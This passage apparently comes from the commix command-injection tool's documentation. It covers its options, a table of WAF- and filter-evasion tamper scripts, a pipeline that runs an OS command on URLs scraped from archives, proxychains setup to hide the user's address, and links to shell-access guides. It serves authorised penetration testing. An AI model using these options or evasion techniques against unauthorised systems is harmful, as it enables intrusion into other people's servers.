It applies to the heuristic test, the results-based payloads, the code evaluation payloads, the false-positive re-check and the out-of-band proof.

> [!NOTE]
> - This is a payload-shape option, not a speed one. The number of requests is unchanged.
> - It cannot help where arithmetic is the technique itself rather than the proof: the time-based and tempfile-based payloads gate their delay on `sleep $((...))`, so a target that rejects arithmetic expansion outright is beyond the reach of those techniques whatever this switch is set to.
> - `--tamper=backticks` is worth trying alongside it, since it moves command substitution from `$(...)` to backticks.

```bash 
python commix.py --url="http://www.target.com/vuln.php?addr=1" --skip-calc 
```

### Skip parameters with empty values during injection tests
Switch: `--skip-empty`

This option skips testing parameters that have empty values, which are generally less likely to be injectable. By focusing only on inputs containing data, it optimizes scan speed and improves accuracy.

> [!NOTE]
> - A parameter is treated as empty whether its value is absent or blank, including when it is the only parameter in the request.

```bash 
python commix.py --url="http://www.target.com/vuln.php?addr=1" --skip-empty
```

### Skip parameters that do not appear to be dynamic
Switch: `--skip-static`

A parameter whose value never changes the page it is sent to is unlikely to reach anything that runs it. This switch leaves such parameters untested.

> [!IMPORTANT]
> - The verdict comes from comparing whole pages, so on a page that is mostly layout a parameter that does reach a shell can still read as static. Where that is a risk, give `--text-only` alongside, which compares the text and leaves the markup out of it.
> - A parameter named with `-p` is tested whatever this switch concludes.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --skip-static --text-only
```

### Compare pages by their textual content
Switch: `--text-only`

This switch compares pages by the text they show, leaving out scripts, styles, comments and the tags around them. On a page that is mostly markup, what a command prints is a handful of characters against kilobytes of layout, and comparing the pages whole makes that difference too small to read.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --text-only
```

### Disable the statistical model for detecting the delay
Switch: `--disable-stats`

An answer that arrives late is ordinarily judged against a model of how long the target takes to answer when nothing is asked of it. This switch turns that model off, so that an answer is read against the delay the payload asked for and nothing else - and the requests that would have filled the model are not spent.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --technique=t --disable-stats
```

### Set max number of failed attempts
Option: `--failed-tries=NUM`

This option limits how many boundary combinations may fail to write the output file before the file-based technique stops trying the web server's document root and offers a temporary directory instead.

Left unset, the limit is the number of combinations there are to try, capped at 50. A set of boundaries small enough to get through is therefore gone through in full first: the combination that answers is as likely to be the last of them as any other, and stopping one short of it makes a perfectly writable document root look unwritable.

```bash 
python commix.py --url="http://www.target.com/vuln.php?addr=1" --failed-tries=3
```

### Run thorough tests only on positive heuristics
Switch: `--smart`

This option enables smart scanning mode, performing in-depth injection tests only when initial heuristic checks suggest a strong chance of vulnerability. It enhances scanning efficiency by reducing unnecessary tests on safe parameters, lowering false positives, and shortening overall scan time.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --smart
```

---

# Miscellaneous options

The miscellaneous options in commix provide additional control over the tool’s behavior and environment. They include settings for dependency management, output formatting, user interface modes, environment simulation, and operational controls such as logging and data management. These options enhance flexibility and usability, allowing users to tailor commix to different testing scenarios, environments, and user preferences beyond core injection functionalities.

### Ignore all required third-party dependencies
Switch: `--ignore-dependencies`

This option instructs commix to ignore all required third-party library dependencies. It is useful when running in environments with partial setups or where dependencies are managed manually, allowing the tool to operate despite missing or incomplete libraries. Use with caution, as skipping dependencies may lead to reduced functionality or unexpected errors.

```bash  
python commix.py --url="http://www.target.com/vuln.php?addr=1" --ignore-dependencies
```

### Available tamper scripts

The scripts below ship with commix and can be selected with `--tamper`, individually or several at a
time. The same list is printed by `--list-tampers`.

Each script declares what it is compatible with, and commix skips one that does not apply to the
target or the technique in use rather than producing a payload that cannot work. The **Applies to**
column below records those restrictions.

| Script | Applies to | Description |
|---|---|---|
| `ansiquote` | ANSI-C quoting, not eval | Rewrites the command names and paths in a given payload as ANSI-C quoted hex ($'\x63\x61\x74'). |
| `backslashes` | POSIX shell, not eval | Adds back slashes (\) between the characters in a given payload. |
| `backticks` | POSIX shell, not `--interpreter` | Uses backticks (&#96;) instead of "$()" for command substitution in a given payload. |
| `caret` | **Windows** | Adds caret symbol (^) between the characters in a given payload. |
| `cmd2loop` | POSIX shell, not eval | Wraps the payload's command in a single-iteration "for" loop, so it is reached through a shell keyword instead of a separator. |
| `cmd2var` | POSIX shell | Splits the name of the user-supplied operating system command across unset shell variables. |
| `cmd2wildcard` | POSIX shell | Replaces the paths in the user-supplied operating system command with wildcards (/[b]in/[c]at). |
| `dollaratsigns` | POSIX shell, not eval | Adds dollar sign followed by an at-sign ($@) between the characters in a given payload. |
| `dollarstars` | POSIX shell, not eval | Adds dollar sign followed by an asterisk ($*) between the characters in a given payload. |
| `doublequotes` | not eval | Adds double quotes (") between the characters in a given payload. |
| `multiplespaces` | any | Adds multiple spaces around operating system commands in a given payload. |
| `nested` | POSIX shell, not eval | Adds double quotes (") around a given payload. |
| `phpconcat` | PHP code injection only | Runs the command through a PHP function named in concatenated pieces ('she'.'ll_e'.'xec'). |
| `phphexname` | PHP code injection only | Runs the command through a PHP function named in hex ("\x73\x68\x65\x6c\x6c\x5f\x65\x78\x65\x63"). |
| `phpserverheaders` | PHP code injection only | Moves the function and the command out of the payload and into HTTP headers it reads back through `$_SERVER`. |
| `printf2echo` | POSIX shell, not eval | Replaces the printf-based ASCII to Decimal `printf "%d" "'$char'"` with `echo -n $char | od -An -tuC | xargs`. |
| `pyhexname` | Python code injection only | Runs the command through a Python module and function named in hex ("\x6f\x73", "\x70\x6f\x70\x65\x6e"). |
| `randomcase` | POSIX shell | Replaces each character in a user-supplied OS command with a random case. |
| `rev` | POSIX shell | Reverses (characterwise) the user-supplied operating system commands in a given payload. |
| `singlequotes` | POSIX shell, not eval | Adds single quotes (') between the characters in a given payload. |
| `slash2env` | POSIX shell, not eval | Replaces slashes (/) with environment variable value "${PATH%%u*}". |
| `sleep2ping` | POSIX shell, time-related only | Replaces "sleep" with the wait between "ping" packets in a given payload. |
| `sleep2timeout` | time-related only | Replaces "sleep" with "timeout" command in a given payload. |
| `sleep2usleep` | POSIX shell, time-related only | Replaces "sleep" with "usleep" command in a given payload. |
| `space2brace` | brace expansion | Replaces the space character (%20) with a brace expansion ({a,b}) in a given payload. |
| `space2htab` | any | Replaces space character (%20) with horizontal tab (%09) in a given payload. |
| `space2ifs` | POSIX shell | Replaces space character (%20) with the internal field separator ($IFS) in a given payload. |
| `space2plus` | any | Replaces space character (%20) with plus (+) in a given payload. |
| `space2vtab` | **Windows** | Replaces space character (%20) with vertical tab (%0b) in a given payload. |
| `uninitializedvariable` | POSIX shell, not eval | Adds (randomly generated) uninitialized bash variables between the characters of each command in a given payload. |
| `xforwardedfor` | any | Appends a fake HTTP header 'X-Forwarded-For' (and similar). |

"POSIX shell" names what the script's syntax needs - `$IFS`, backticks, `printf` and the like - and
is enforced by skipping the script on a Windows target; "not eval" means the script is skipped when
testing for code injection (i.e. with `--eval`); "time-related only" means it applies to the
time-based and tempfile-based techniques alone.

"brace expansion" and "ANSI-C quoting" are each narrower than "POSIX shell": the target's shell has
to expand `{a,b}` where a command is expected, or read `$'\x63'` back as the character it names.
`bash` and `ksh` do both; a strict POSIX shell such as `dash` does neither, and a script needing one
of them simply finds nothing rather than reporting a target wrongly.

"PHP code injection only" and "Python code injection only" are the constraints that run the other
way. Those scripts rewrite the language the target evaluates rather than the shell it reaches, so
each applies only with its own `--eval` language and is skipped everywhere else - including against
a target that answers as a command shell.

`cmd2loop` decides what it can wrap from the payload in front of it rather than from the run it is
part of. It leaves the heuristic checks alone, because those ask the same question over several
separators at once so that whichever one the target honours answers it, and a loop would leave a
single command where there were three alternatives; the cmd.exe shape of those checks is passed
over on the same terms, recognised by what the payload carries instead of by an operating system
that is still a guess. Everything else - a payload that chains its steps with the separator being
tested - is wrapped whole, so the results-based, time-based, file-based and out-of-band techniques are
all covered, and a payload ending in a comment keeps that comment last so it still swallows
whatever the target's own command line carries after the injection point.

Several scripts given together are applied in a fixed order, each one transforming what the last
produced, so their effects combine rather than replacing one another. Each is applied once per
payload, to that payload alone - nothing a script does to one carries over into the next.

### Show available tamper scripts
Switch: `--list-tampers`

This option displays a list of tamper scripts included with commix. These scripts help bypass filters, Web Application Firewalls (WAFs), or input validation mechanisms during testing, allowing users to select the most suitable tamper script for their target.

```bash  
python commix.py --list-tampers
```

### Alert on successful injection detection
Option: `--alert=ALERT`

This option executes the specified host operating system command(s) immediately when an injection point is detected. It enables automated responses such as triggering alerts, running custom scripts, or integrating with external monitoring tools upon successful vulnerability discovery.

```bash  
python commix.py --url="http://www.target.com/vuln.php?addr=1" --alert="sh sample.sh"
```

### Disable file logging
Switch: `--no-logging`

This option disables logging output to files, displaying all results exclusively in the console. It is useful for ephemeral testing scenarios or when privacy concerns require avoiding the creation of persistent log files.

```bash  
python commix.py --url="http://www.target.com/vuln.php?addr=1" --no-logging
```

### Clean up the files commix left on the target
Switch: `--cleanup`

The file-based and tempfile-based techniques work by writing a file on the target and reading it back, so a run that used one leaves it behind. Ordinarily commix asks, once per file, whether to delete it. This switch answers yes in advance and removes them without asking.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --cleanup
```

> [!NOTE]
> - Only files commix itself created are removed, and only from targets where it can still execute a command to do it.
> - What could not be removed is named at the end of the run, so nothing is left behind silently.

### Safely remove all data directory content
Switch: `--purge`

This option safely removes all data stored by commix in its data directory, including cache files, session data, and logs. It helps reset the tool’s state between tests to ensure a clean scanning environment without residual information from previous runs.

```bash  
python commix.py --url="http://www.target.com/vuln.php?addr=1" --purge
```

### Adjust options for unstable connections
Switch: `--unstable`

This switch doubles the delay, the retries and the timeout the run works with, which suits a target reached over a connection that drops or answers unevenly.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --unstable
```

### Skip heuristic WAF/IPS detection
Switch: `--skip-waf`

This option disables commix’s heuristic detection of Web Application Firewalls (WAF), or other security mechanisms. It is useful when such detection mechanisms introduce false positives, slow down the scan, or interfere with payload delivery. Disabling WAF/IPS detection can improve performance and reduce noise in known environments but may also prevent commix from adapting payloads to bypass security filters.

When protection *is* found, commix asks whether to try getting past it and, if allowed, turns on the evasion that suits the target: chunked transfer encoding when the request carries POST data, and a set of tamper scripts covering the whitespace, the command names, the character casing and the client address that the request appears to come from. The set is chosen for the identified operating system, and it is stored in the session, so a resumed scan replays whatever got through the first time. Providing `--tamper` yourself turns this off, since the choice of evasion is then yours.

Should everything still be blocked, the evasion is stepped up to a heavier set - one that breaks up the command names differently and moves to another whitespace character - and the techniques are tried again with it. What was detected and what was turned on is written to the JSON report, when one is requested with `--report-json`, so a finding reached through evasion is not left looking like one against an unprotected target.

```bash  
python commix.py --url="http://www.target.com/vuln.php?addr=1" --skip-waf
```


### Run in offline mode
Switch: `--offline`

This option runs commix in offline mode, disabling update checks and any internet connectivity requirements. It is especially useful in restricted or air-gapped environments where external network access is limited or unavailable, ensuring uninterrupted operation without relying on external resources.

```bash  
python commix.py --offline
```

### Use simple wizard interface for beginners
Switch: `--wizard`

This option starts a simple, guided interactive wizard tailored for beginner users. It walks you through essential configuration steps in a clear, step-by-step manner, making the scanning process easier to understand and use, especially for newcomers.

```bash  
python commix.py --wizard
```

### Disable colored console output
Switch: `--disable-coloring`

This option disables colored output in the console, producing plain text instead. It is useful when logging scan results to files, or when running commix in terminals that do not support color formatting, ensuring readability and compatibility.

```bash  
python commix.py --url="http://www.target.com/vuln.php?addr=1" --disable-coloring
```

---

## Advanced usage tips

### Parsing target addresses from piped input (`stdin`) 
Commix supports reading target URLs directly from standard input (`stdin`), allowing seamless integration with other tools in a command-line pipeline. This enables powerful automation workflows where targets are dynamically discovered and tested in real-time without manual intervention.

Instead of specifying the `--url` option manually, you can pipe a list of URLs into commix. This is particularly useful when combining commix with reconnaissance tools such as:

- [`waybackurls`](https://github.com/tomnomnom/waybackurls) (for extracting historical URLs from the Wayback Machine)
- [`gau`](https://github.com/lc/gau) (GetAllURLs - for fetching known URLs from public sources)
- or custom scripts that generate or filter URLs dynamically

Commix will parse each line of input as a potential target, applying its injection detection logic accordingly.

**Advantages:**  
- Automation-friendly: Ideal for CI/CD pipelines and bug bounty workflows.
- Scalable: Test large volumes of URLs with minimal manual effort.
- Filterable: Combine with `grep`, `jq`, or `awk` to include/exclude certain patterns before testing.

```bash
echo "www.target.com" | waybackurls | grep vuln.php | python commix.py --data="addr=1" --os-cmd="whoami" --batch
```

### Using `SOCKS` proxies

Commix supports proxy usage via the `--proxy` option, but this is limited to `HTTP` and `HTTPS` proxies only. This limitation means that `SOCKS4` or `SOCKS5` proxies are **not supported natively**. 

ProxyChains is a powerful tool that enables transparent routing of all TCP traffic through one or more `SOCKS` proxies, such as a remote VPS `SOCKS` tunnel. It supports multi-hop `SOCKS` proxy chaining (e.g., Tor → SSH Tunnel → VPS), providing enhanced anonymity and routing flexibility. This makes it ideal for applications like commix, which do not natively support `SOCKS` proxies, allowing them to benefit from `SOCKS`-based tunneling **without requiring any internal configuration changes**.

To configure ProxyChains, edit its configuration file - typically located at `/etc/proxychains.conf` for system-wide settings or `~/.proxychains/proxychains.conf` for per-user configurations. Then, add your `SOCKS` proxy entry at the end of the file:

```bash
# remote SOCKS proxy
# socks5 your.proxy.ip 1080
```

> [!IMPORTANT]
> To prevent DNS leaks - where DNS requests bypass the proxy and could reveal your real IP address - make sure to uncomment or add the `proxy_dns` directive in your ProxyChains configuration file. Enabling this setting ensures that all DNS queries are routed through the proxy chain, maintaining your anonymity and privacy.

```bash
proxychains python commix.py --url="http://www.target.com/vuln.php?addr=1"
```

### Bridging `SOCKS` with `HTTP` proxy for traffic inspection

If you want to inspect or manipulate commix traffic in Burp Suite but your network only provides access to a `SOCKS` proxy, you’ll need to set up a local `HTTP` proxy endpoint that forwards traffic through the `SOCKS` proxy. This acts as a "bridge" converting `SOCKS`-level traffic (which commix doesn’t natively support) into an `HTTP` proxy interface that commix can interact with.

Tools like [redsocks](https://github.com/darkk/redsocks) or `proxychains` + Burp Suite listener can handle this bridging. Configure commix to use the local `HTTP` proxy via the `--proxy` option. Once the `SOCKS-to-HTTP` bridge is live (e.g., on `127.0.0.1:8080`), you can instruct commix to route its traffic through it like so.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --proxy="http://127.0.0.1:8080"
```

> This allows commix to function as if it’s using a regular `HTTP` proxy, while the traffic is actually being tunneled over `SOCKS`.

---

## Exploitation Guides
Dive deeper into commix’s features with practical, battle-tested strategies that boost your testing efficiency and fine-tune your precision in real-world scenarios.

* Dive into a rich collection of practical, real-world examples demonstrating how commix can be leveraged against popular vulnerable targets such as DVWA, Mutillidae, and various specialized testbeds. The **[usage examples](https://github.com/commixproject/commix/wiki/Usage-examples)** section offers step-by-step examples illustrating everything from simple injection points to complex exploitation scenarios.

* Master the art of evasion with advanced payload tricks, creative encoding methods, and innovative techniques designed to bypass common input sanitization routines and Web Application Firewalls (WAFs). The **[filters bypass examples](https://github.com/commixproject/commix/wiki/Filters-bypass-examples)** section, covers a range of evasion techniques - such as whitespace manipulation, character encoding, separator chaining, and other advanced methods - to help you effectively bypass defenses.

* Unlock the power of commix with comprehensive examples for gaining interactive access to your target systems. The **[getting shells](https://github.com/commixproject/commix/wiki/Getting-shells)** section offers step-by-step examples on delivering, triggering, and maintaining reliable shell access throughout your assessments.

---
